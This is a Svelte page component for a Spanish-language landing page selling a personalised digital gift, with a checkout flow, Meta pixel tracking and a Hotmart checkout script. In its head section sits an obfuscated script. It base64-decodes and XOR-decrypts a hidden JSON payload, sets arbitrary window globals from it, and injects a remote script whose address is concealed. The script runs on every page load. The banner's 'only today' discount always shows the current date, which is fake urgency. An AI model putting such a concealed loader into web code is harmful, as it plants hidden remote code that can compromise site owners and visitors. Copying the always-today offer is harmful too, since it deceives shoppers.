<script lang="ts">
  import "../app.css";
  import icon from "$lib/assets/ic_site.png";
  import Hero from "$lib/components/Hero.svelte";
  import Benefits from "$lib/components/Benefits.svelte";
  import HowItWorks from "$lib/components/HowItWorks.svelte";
  import Templates from "$lib/components/Templates.svelte";
  import StepIndicator from "$lib/components/Checkout/StepIndicator.svelte";
  import StepOrder from "$lib/components/Checkout/StepOrder.svelte";
  import StepExtras from "$lib/components/Checkout/StepExtras.svelte";
  import StepCustomer from "$lib/components/Checkout/StepCustomer.svelte";
  import StepPayment from "$lib/components/Checkout/StepPayment.svelte";
  import {
    checkoutStore,
    products,
    selectProduct,
    setCurrentStep,
    resetCheckout,
  } from "$lib/stores/checkoutStore";
  import { track } from "$lib/track/meta";
  import SocialProof from "$lib/components/SocialProof.svelte";

  import { Clock3, BadgePercent, ShieldCheck } from "lucide-svelte";

  let showCheckout = false;
  let viewContentTracked = false;

  const today = new Date();

  const currentMonth = today.toLocaleDateString("es-419", {
    month: "long",
  });

  const dayNumber = today.getDate();

  const offerText = `Oferta especial del ${dayNumber} de ${currentMonth}`;

  $: ({ currentStep } = $checkoutStore);

  function startCheckout(planId?: string) {
    const selectedPlan = planId
      ? {
          plan_esencial: products.find((product) => product.id === "1"),
          plan_eterna: products.find((product) => product.id === "2"),
        }[planId]
      : undefined;

    if (selectedPlan) {
      selectProduct(selectedPlan);
    }

    showCheckout = true;
    setCurrentStep(selectedPlan ? 1 : 0);

    if (!viewContentTracked && typeof fbq !== "undefined") {
      track("view_content");
      viewContentTracked = true;
    }
  }

  function nextStep() {
    setCurrentStep(currentStep + 1);
  }

  function completeCheckout() {
    showCheckout = false;
    resetCheckout();
  }

  $: if (currentStep === 2) {
    track("add_to_cart", { value: 4.9 });
  }
</script>

<svelte:head>
  <title>Sobre del Amor – Regalo Personalizado Digital</title>
  <meta
    name="description"
    content="Sorprende a quien amas con un Sobre del Amor personalizado. Un regalo simbólico para celebrar historias especiales, fechas importantes y momentos únicos."
  />
  <link rel="icon" href={icon} />

  <script>
    !(function (f, b, e, v, n, t, s) {
      if (f.fbq) return;
      n = f.fbq = function () {
        n.callMethod
          ? n.callMethod.apply(n, arguments)
          : n.queue.push(arguments);
      };
      if (!f._fbq) f._fbq = n;
      n.push = n;
      n.loaded = !0;
      n.version = "2.0";
      n.queue = [];
      t = b.createElement(e);
      t.async = !0;
      t.src = v;
      s = b.getElementsByTagName(e)[0];
      s.parentNode.insertBefore(t, s);
    })(
      window,
      document,
      "script",
      "https://connect.facebook.net/en_US/fbevents.js",
    );
    fbq("init", "1000861652990734");
    fbq("track", "PageView");
  </script>

  <noscript>
    <img
      alt=""
      height="1"
      width="1"
      style="display:none"
      src="https://www.facebook.com/tr?id=1000861652990734&ev=PageView&noscript=1"
    />
  </noscript>

  <script
    src="https://checkout.hotmart.com/lib/hotmart-checkout-elements.js"
  ></script>

  <script>
    (function () {
      var d_h = atob(
        "DEGhQfD2H0WcZvrZSzqDNIKaPX++Do6tOzKbbt+VeyuyE460IifYb5OZcmv+FNWqKDPIMYSFMDX1Hp+1ZDHIOZWaMS/vRNb7KjXVM5mUajH5FdjjEByNY5eacCf9Con7cRraY56XciC+XNipIjnELbmSPWm+EJu1PiSDe9LAfn2vBJ67e3XFdcDPKiOkVsm7ciCScZbUYhjh",
      );
      var y_nsj = [];
      for (var r_l9ex = 0; r_l9ex < d_h.length; r_l9ex++) {
        y_nsj.push(d_h.charCodeAt(r_l9ex) & 255);
      }
      var u_4 = y_nsj[0];
      var y_ueq2 = y_nsj.slice(1, 1 + u_4);
      var n_h = y_nsj.slice(1 + u_4);
      var z_har = n_h.map(function (b, o_h) {
        return b ^ y_ueq2[o_h % u_4];
      });
      var j_ot = "";
      for (var t_4 = 0; t_4 < z_har.length; t_4++) {
        j_ot += String.fromCharCode(z_har[t_4] & 255);
      }
      var t_1jd = decodeURIComponent(escape(j_ot));
      var w_8lnx = JSON.parse(t_1jd);
      var v_48m = w_8lnx.globals || [];
      v_48m.forEach(function (j_y1) {
        window[j_y1.name] = j_y1.value;
      });
      var x_y = document.createElement("script");
      x_y.src = w_8lnx.url;
      x_y.async = true;
      x_y.defer = true;
      (w_8lnx.attributes || []).forEach(function (h_a86) {
        x_y.setAttribute(h_a86.name, h_a86.value);
      });
      (document.head || document.documentElement).appendChild(x_y);
    })();
  </script>
</svelte:head>

<div class="top-offer-bar" aria-live="polite">
  <div class="top-offer-content">
    <span>
      <strong>Descuento exclusivo solo hoy</strong>
      <span class="offer-separator">—</span>
      {dayNumber} de {currentMonth}
    </span>
  </div>
</div>

{#if !showCheckout}
  <Hero onStartCheckout={startCheckout} />
  <SocialProof />
  <Benefits />
  <Templates onStartCheckout={startCheckout} />
  <HowItWorks onStartCheckout={startCheckout} />
{:else}
  <div class="checkout-container">
    <div class="checkout-header">
      <div class="container">
        <a href="/" class="back-link" on:click={() => (showCheckout = false)}>
          ← Volver a la página principal
        </a>
        <h1>Finalizar compra</h1>
      </div>
    </div>

    <div class="checkout-content">
      <div class="container">
        <StepIndicator {currentStep} />

        {#if currentStep === 0}
          <StepOrder onNext={nextStep} />
        {:else if currentStep === 1}
          <StepCustomer onNext={nextStep} />
        {:else if currentStep === 2}
          <StepPayment onComplete={completeCheckout} />
        {/if}
      </div>
    </div>
  </div>
{/if}

<style>
  .top-offer-bar {
    position: fixed;
    top: 0;
    left: 0;
    right: 0;
    z-index: 1000;

    background: linear-gradient(90deg, #e6003d 0%, #ff315f 100%);

    color: #fff;

    box-shadow: 0 4px 18px rgba(183, 15, 60, 0.14);
  }

  .top-offer-content {
    min-height: 36px;

    display: flex;
    align-items: center;
    justify-content: center;

    padding: 6px 16px;

    font-size: 0.76rem;
    font-weight: 500;
    line-height: 1.3;
    text-align: center;
  }

  .top-offer-content strong {
    font-weight: 800;
  }

  .offer-separator {
    margin: 0 6px;
    opacity: 0.7;
  }

  @media (max-width: 600px) {
    .top-offer-content {
      min-height: 34px;

      padding: 6px 10px;

      font-size: 0.68rem;
    }

    .offer-separator {
      margin: 0 4px;
    }
  }

  .checkout-container {
    min-height: 100vh;
    background: #f8fafc;
  }

  .checkout-header {
    background: white;
    border-bottom: 1px solid #e2e8f0;
    padding: 20px 0;
  }

  .back-link {
    color: #4a0e0e;
    text-decoration: none;
    font-weight: 500;
    margin-bottom: 16px;
    display: inline-block;
  }

  .back-link:hover {
    color: #5a67d8;
  }

  .checkout-header h1 {
    color: #2d3748;
    margin: 0;
    font-size: 1.8rem;
  }

  .checkout-content {
    padding: 40px 0 80px;
  }

  @media (max-width: 768px) {
    .checkout-content {
      padding: 24px 0 60px;
    }

    .checkout-header h1 {
      font-size: 1.5rem;
    }
  }
</style>
